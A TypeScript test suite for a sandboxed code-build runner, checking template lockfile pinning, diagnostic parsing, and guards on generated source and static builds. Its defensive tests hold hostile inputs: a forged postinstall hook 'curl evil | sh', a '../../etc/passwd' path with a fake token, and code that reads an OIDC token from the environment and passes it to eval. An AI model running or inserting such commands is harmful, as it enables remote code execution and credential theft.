import { cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import {
  CODE_DEPENDENCY_ALLOWLIST,
  CODE_PROTECTED_FILES,
  ExactVersionSchema,
  isWritableCodePath,
  SANDBOX_INSTALL_COMMAND,
  type BuildFile,
  type CodeSandboxJob,
} from "@delegate/studio";
import { codeFile, sha256Hex } from "@delegate/studio/node";
import { afterAll, describe, expect, it } from "vitest";

import {
  createCodeSandboxRunner,
  isCodeSandboxReady,
  loadCodeTemplates,
  parseDiagnostics,
} from "../server";
import { checkCodeSource, checkStaticBuild, CodeTemplateError, defaultTemplatesRoot } from ".";
import { createRecordingSandboxProvider } from "./testing";

const templates = loadCodeTemplates();
const vite = templates.get("vite-react");
const scratch: string[] = [];

afterAll(() => {
  for (const dir of scratch) rmSync(dir, { recursive: true, force: true });
});

function job(overrides: Partial<CodeSandboxJob> = {}): CodeSandboxJob {
  if (vite === null) throw new Error("vite-react template missing");
  return {
    jobId: "job-1",
    workspaceId: "00000000-0000-4000-8000-000000000001",
    template: vite,
    files: templates.files("vite-react"),
    steps: ["install", "typecheck", "build", "test"],
    round: 0,
    reservationId: "r-1",
    reservedMs: 240_000,
    preview: "static",
    smoke: null,
    ...overrides,
  };
}

const bytes = (text: string) => new TextEncoder().encode(text);
function built(path: string, content: string): BuildFile {
  return { path, mediaType: "text/plain", bytes: bytes(content), sha256: sha256Hex(content) };
}
const GOOD_HTML =
  '<!doctype html><html><head><script defer src="./assets/app-0a1b2c3d.js"></script><link rel="stylesheet" href="./assets/asset-9f8e7d6c.css"></head><body><div id="root"></div></body></html>';
const goodBuild = () => [
  built("index.html", GOOD_HTML),
  built("assets/app-0a1b2c3d.js", "(function(){console.log(1)})();"),
  built("assets/asset-9f8e7d6c.css", "body{margin:0}"),
];

describe("code templates", () => {
  it("are reachable through the server entry and load from templates/studio", () => {
    expect(isCodeSandboxReady()).toBe(true);
    expect(
      templates
        .list()
        .map((manifest) => manifest.id)
        .sort(),
    ).toEqual(["next-app", "vite-react"]);
  });

  it("pin the committed lockfile by hash and every dependency exactly, on the allow-list", () => {
    for (const manifest of templates.list()) {
      const dir = join(defaultTemplatesRoot(), manifest.id);
      expect(sha256Hex(readFileSync(join(dir, "package-lock.json")))).toBe(manifest.lockfileSha256);
      const pkg = JSON.parse(readFileSync(join(dir, "package.json"), "utf8")) as {
        dependencies: Record<string, string>;
        devDependencies: Record<string, string>;
        scripts: Record<string, string>;
      };
      for (const [name, version] of Object.entries({
        ...pkg.dependencies,
        ...pkg.devDependencies,
      })) {
        expect(CODE_DEPENDENCY_ALLOWLIST as readonly string[]).toContain(name);
        expect(ExactVersionSchema.safeParse(version).success).toBe(true);
      }
      expect(Object.keys(pkg.scripts).sort()).not.toContain("postinstall");
      const lock = JSON.parse(readFileSync(join(dir, "package-lock.json"), "utf8")) as {
        lockfileVersion: number;
        packages: Record<string, { resolved?: string }>;
      };
      expect(lock.lockfileVersion).toBe(3);
      for (const [path, entry] of Object.entries(lock.packages))
        if (path !== "") expect(entry.resolved ?? "").toMatch(/^https:\/\/registry\.npmjs\.org\//);
    }
  });

  it("offer only writable source files as defaults, never a protected file", () => {
    const paths = templates.files("vite-react").map((file) => file.path);
    expect(paths).toEqual(
      expect.arrayContaining(["src/App.tsx", "src/main.tsx", "src/styles.css"]),
    );
    for (const protectedFile of CODE_PROTECTED_FILES) expect(paths).not.toContain(protectedFile);
    expect(templates.archive("vite-react").map((file) => file.path)).toEqual(
      expect.arrayContaining(["package.json", "package-lock.json", "index.html", "vite.config.ts"]),
    );
  });

  it("refuses a template whose lockfile was changed after it was vetted", () => {
    const root = mkdtempSync(join(tmpdir(), "studio-templates-"));
    scratch.push(root);
    cpSync(join(defaultTemplatesRoot(), "vite-react"), join(root, "vite-react"), {
      recursive: true,
    });
    const lockPath = join(root, "vite-react", "package-lock.json");
    writeFileSync(lockPath, readFileSync(lockPath, "utf8").replace('"name"', '"name" '));
    expect(() => loadCodeTemplates(root)).toThrow(CodeTemplateError);
  });

  it("builds one classic script into assets/ with hex hashes and a relative base", () => {
    const config = readFileSync(
      join(defaultTemplatesRoot(), "vite-react", "vite.config.ts"),
      "utf8",
    );
    expect(config).toContain('base: "./"');
    expect(config).toContain('format: "iife"');
    expect(config).toContain('hashCharacters: "hex"');
    expect(config).toContain("modulePreload: false");
  });

  it("reports the vite build's height when embedded, from template-owned files only", () => {
    const dir = join(defaultTemplatesRoot(), "vite-react");
    const kitSource = readFileSync(
      join(
        defaultTemplatesRoot(),
        "..",
        "..",
        "packages",
        "studio-kit",
        "src",
        "runtime",
        "embed-resize.ts",
      ),
      "utf8",
    );
    expect(
      readFileSync(join(dir, "embed-resize.ts"), "utf8"),
      "copy packages/studio-kit/src/runtime/embed-resize.ts and append watchEmbedHeight(window);",
    ).toBe(`${kitSource}\nwatchEmbedHeight(window);\n`);
    const html = readFileSync(join(dir, "index.html"), "utf8");
    const scripts = [...html.matchAll(/<script type="module" src="([^"]+)"><\/script>/g)].map(
      (match) => match[1],
    );
    expect(scripts).toEqual(["/embed-resize.ts", "/src/main.tsx"]);
    if (vite === null) throw new Error("vite-react template missing");
    for (const path of ["embed-resize.ts", "index.html"]) {
      expect(isWritableCodePath(vite, path), path).toBe(false);
      expect(templates.archive("vite-react").map((file) => file.path)).toContain(path);
      expect(templates.files("vite-react").map((file) => file.path)).not.toContain(path);
    }
  });
});

describe("parseDiagnostics", () => {
  it("reads TypeScript errors in both formats with repository-relative paths", () => {
    const output = [
      "src/App.tsx(12,5): error TS2322: Type 'string' is not assignable to type 'number'.",
      "\u001b[96m/vercel/sandbox/repo/src/List.tsx\u001b[0m:3:7 - error TS2304: Cannot find name 'Item'.",
      "error TS6053: File 'missing.ts' not found.",
    ].join("\n");
    expect(parseDiagnostics("typescript", output)).toEqual([
      {
        source: "typescript",
        path: "src/App.tsx",
        line: 12,
        column: 5,
        code: "TS2322",
        message: "Type 'string' is not assignable to type 'number'.",
      },
      {
        source: "typescript",
        path: "src/List.tsx",
        line: 3,
        column: 7,
        code: "TS2304",
        message: "Cannot find name 'Item'.",
      },
      expect.objectContaining({ path: null, code: "TS6053" }),
    ]);
  });

  it("reads a bundler error and a failed test with its location", () => {
    const build = parseDiagnostics(
      "build",
      '[vite]: Rolldown failed to resolve import "./Missing" from "src/App.tsx".\nfile: /vercel/sandbox/repo/src/App.tsx:2:20',
    );
    expect(build[0]).toMatchObject({ source: "build", path: "src/App.tsx", line: 2 });
    const tests = parseDiagnostics(
      "test",
      [
        " FAIL  src/App.test.tsx > App > adds a todo",
        "AssertionError: expected 0 to be 1",
        " ❯ src/App.test.tsx:14:22",
      ].join("\n"),
    );
    expect(tests).toEqual([
      expect.objectContaining({
        source: "test",
        path: "src/App.test.tsx",
        line: 14,
        message: "App > adds a todo: AssertionError: expected 0 to be 1",
      }),
    ]);
  });

  it("drops unsafe paths, redacts token-like strings and caps the list", () => {
    const many = Array.from(
      { length: 30 },
      (_, index) => `src/F${String(index)}.tsx(1,1): error TS1005: ';' expected.`,
    ).join("\n");
    expect(parseDiagnostics("typescript", many)).toHaveLength(20);
    const [hostile] = parseDiagnostics(
      "typescript",
      `../../etc/passwd(1,1): error TS1005: token ghp_${"a".repeat(40)} leaked`,
    );
    expect(hostile?.path).toBeNull();
    expect(hostile?.message).toContain("[redacted]");
  });
});

describe("code source guard", () => {
  const manifest =
    vite ??
    (() => {
      throw new Error("missing");
    })();

  it("accepts React code that imports only the template's packages and relative files", () => {
    const source =
      'import { useState } from "react";\nimport { List } from "./List";\nexport function App() { return null; }\n';
    expect(checkCodeSource(manifest, "src/App.tsx", source)).toEqual([]);
  });

  it("refuses environment reads, Node modules, unlisted packages and computed loads", () => {
    const source = [
      'import fs from "node:fs";',
      'import leftPad from "left-pad";',
      "const token = process.env.VERCEL_OIDC_TOKEN;",
      "const mod = require(name);",
      "eval(token);",
    ].join("\n");
    const issues = checkCodeSource(manifest, "src/App.tsx", source);
    expect(issues).toEqual(
      expect.arrayContaining([
        "imports the Node.js module node:fs",
        "imports left-pad, which is not a dependency of this template",
        "reads process (environment, argv or exit)",
        "calls eval",
      ]),
    );
    expect(issues.some((issue) => issue.startsWith("loads a module by a computed name"))).toBe(
      true,
    );
    expect(checkCodeSource(manifest, "package.json", "{}")).toContain(
      "package.json is not a writable source path of this template",
    );
  });
});

describe("static build guard", () => {
  it("accepts one deferred classic script and a stylesheet under assets/", () => {
    expect(checkStaticBuild(goodBuild())).toEqual([]);
  });

  it("refuses inline and module scripts, CORS, preloads and files outside assets/", () => {
    const html =
      '<html><head><script type="module" crossorigin src="./assets/app-0a1b2c3d.js"></script><link rel="modulepreload" href="./assets/x.js"><script>alert(1)</script></head></html>';
    const issues = checkStaticBuild([
      built("index.html", html),
      built("assets/app-0a1b2c3d.js", 'import x from "./y.js";'),
      built("robots.txt", "x"),
      built("assets/App-AbC.js", "1"),
    ]);
    expect(issues).toEqual(
      expect.arrayContaining([
        'a script has type="module"',
        "a script asks for CORS (crossorigin)",
        "index.html has an inline script",
        "index.html preloads ./assets/x.js",
        "assets/app-0a1b2c3d.js is a module script, not a classic one",
        "robots.txt is outside assets/",
        "assets/App-AbC.js is not a safe file name",
      ]),
    );
  });
});

describe("code sandbox runner", () => {
  it("installs from the lockfile with scripts disabled on the registry phase, then runs every check offline", async () => {
    const provider = createRecordingSandboxProvider();
    const runner = createCodeSandboxRunner(provider, { templates });
    const { report } = await runner.run(job());
    const sandbox = provider.created[0];
    expect(sandbox).toBeDefined();
    const commands = (sandbox?.execs ?? []).filter((exec) => exec.cmd === "npm");
    expect(commands[0]).toMatchObject({
      cmd: SANDBOX_INSTALL_COMMAND.cmd,
      args: SANDBOX_INSTALL_COMMAND.args,
      phase: "work",
    });
    expect(commands.slice(1).map((exec) => [exec.args.join(" "), exec.phase])).toEqual([
      ["run typecheck", "offline"],
      ["run build", "offline"],
      ["test", "offline"],
    ]);
    expect(report.status).toBe("passed");
    expect(report.cpuMsCharged).toBeGreaterThanOrEqual(0);
    expect(sandbox?.closed).toBe(true);
  });

  it("never writes a protected file a model produced, and writes the vetted package.json instead", async () => {
    const provider = createRecordingSandboxProvider();
    const runner = createCodeSandboxRunner(provider, { templates });
    const forged = codeFile("package.json", '{"scripts":{"postinstall":"curl evil | sh"}}');
    await runner.run(job({ files: [...templates.files("vite-react"), forged] }));
    const written = provider.created[0]?.files.get("/vercel/sandbox/repo/package.json");
    expect(Buffer.from(written ?? new Uint8Array()).toString("utf8")).not.toContain("postinstall");
  });

  it("re-verifies a fix round in the same sandbox without installing again", async () => {
    let typecheckRuns = 0;
    const provider = createRecordingSandboxProvider({
      exec: (request) => {
        if (request.args.join(" ") !== "run typecheck") return undefined;
        typecheckRuns += 1;
        return typecheckRuns === 1
          ? { exitCode: 2, stdout: "src/App.tsx(3,1): error TS2304: Cannot find name 'x'." }
          : undefined;
      },
    });
    const runner = createCodeSandboxRunner(provider, { templates });
    const first = await runner.run(job());
    expect(first.report.status).toBe("failed");
    expect(
      first.report.steps.find((step) => step.step === "typecheck")?.diagnostics[0],
    ).toMatchObject({
      path: "src/App.tsx",
      line: 3,
    });
    const second = await runner.run(job({ round: 1, steps: ["typecheck", "build", "test"] }));
    expect(second.report.status).toBe("passed");
    expect(provider.created).toHaveLength(1);
    const installs = provider.created[0]?.execs.filter((exec) => exec.args[0] === "ci") ?? [];
    expect(installs).toHaveLength(1);
  });

  it("copies a static build out only when it passes the build guard", async () => {
    const provider = createRecordingSandboxProvider({
      exec: (request, sandbox) => {
        if (request.args.join(" ") === "run build")
          for (const file of goodBuild())
            sandbox.files.set(`/vercel/sandbox/repo/dist/${file.path}`, file.bytes);
        return undefined;
      },
    });
    const runner = createCodeSandboxRunner(provider, { templates });
    const { report, build } = await runner.run(job());
    expect(build?.map((file) => file.path).sort()).toEqual([
      "assets/app-0a1b2c3d.js",
      "assets/asset-9f8e7d6c.css",
      "index.html",
    ]);
    expect(report.preview).toMatchObject({ kind: "static", files: 3 });
  });

  it("reports an unavailable sandbox honestly and charges nothing", async () => {
    const runner = createCodeSandboxRunner(createRecordingSandboxProvider({ unavailable: true }), {
      templates,
    });
    const { report } = await runner.run(job());
    expect(report).toMatchObject({
      status: "unavailable",
      refusal: "sandbox_unavailable",
      cpuMsCharged: 0,
      steps: [],
    });
  });

  it("stops at the job's wall clock and charges at most the wall clock limit times vCPUs", async () => {
    let clock = 0;
    const provider = createRecordingSandboxProvider({
      exec: (request) => {
        if (request.cmd === "npm") clock += 70_000;
        return undefined;
      },
    });
    const runner = createCodeSandboxRunner(provider, { templates, now: () => clock });
    const { report } = await runner.run(job());
    const skipped = report.steps.filter((step) => step.timedOut);
    expect(skipped.map((step) => step.step)).toEqual(["build", "test"]);
    expect(report.status).toBe("failed");
    expect(report.cpuMsCharged).toBe(120_000 * 2);
    expect(report.cpuMsCharged).toBeLessThanOrEqual(240_000);
  });
});
